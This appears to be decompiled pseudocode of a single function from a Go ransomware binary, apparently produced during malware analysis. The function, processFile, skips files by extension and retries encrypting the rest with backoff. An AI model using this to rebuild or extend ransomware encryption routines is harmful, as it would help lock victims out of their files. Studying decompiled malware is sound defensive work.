
/* WARNING: Unknown calling convention */
/* Name: main.(*EncryptionEngine).processFile
   Start: 004da660
   End: 004da740 */

void main___EncryptionEngine__processFile
               (main_EncryptionEngine *param_1,undefined8 param_2,undefined8 param_3)

{
  char extraout_AL;
  int extraout_RAX;
  int iVar1;
  int extraout_RBX;
  int unaff_R14;
  main_EncryptionEngine *pmStack0000000000000008;
  undefined8 uStack0000000000000010;
  undefined8 uStack0000000000000018;
  undefined8 in_stack_ffffffffffffffd0;
  undefined8 in_stack_ffffffffffffffd8;
  undefined8 in_stack_ffffffffffffffe0;
  undefined1 uVar2;
  undefined8 in_stack_ffffffffffffffe8;
  
  pmStack0000000000000008 = param_1;
  uStack0000000000000018 = param_3;
  uStack0000000000000010 = param_2;
                    /* /root/victims/ransom/daf/enc.go:319 */
  while (uVar2 = (undefined1)in_stack_ffffffffffffffe8,
        &stack0x00000000 <= *(undefined1 **)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:319 */
    runtime_morestack_noctxt();
  }
                    /* /usr/local/go/src/internal/stringslite/strings.go:21 */
                    /* /root/victims/ransom/daf/enc.go:321 */
  strings_ToLower(uStack0000000000000010,uStack0000000000000018);
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/strings/strings.go#L522}
                        */
                    /* /usr/local/go/src/internal/stringslite/strings.go:21 */
  if (4 < extraout_RBX) {
    runtime_memequal(in_stack_ffffffffffffffd0,in_stack_ffffffffffffffd8,in_stack_ffffffffffffffe0,
                     uVar2);
                    /* /root/victims/ransom/daf/enc.go:321 */
    if (extraout_AL != '\0') {
                    /* /root/victims/ransom/daf/enc.go:322 */
      return;
    }
  }
                    /* /root/victims/ransom/daf/enc.go:331 */
  iVar1 = 0;
                    /* /root/victims/ransom/daf/enc.go:321 */
  while( true ) {
    if (4 < iVar1) {
                    /* /root/victims/ransom/daf/enc.go:331 */
      main___EncryptionEngine__recordFailure(pmStack0000000000000008);
                    /* /root/victims/ransom/daf/enc.go:332 */
      return;
    }
                    /* /root/victims/ransom/daf/enc.go:326 */
    main___EncryptionEngine__encryptFile
              (pmStack0000000000000008,uStack0000000000000010,uStack0000000000000018);
    if (extraout_RAX == 0) break;
                    /* /root/victims/ransom/daf/enc.go:329 */
    iVar1 = iVar1 + 1;
    time_Sleep(iVar1 * 100000000);
                    /* /root/victims/ransom/daf/enc.go:325 */
  }
                    /* /root/victims/ransom/daf/enc.go:327 */
  return;
}

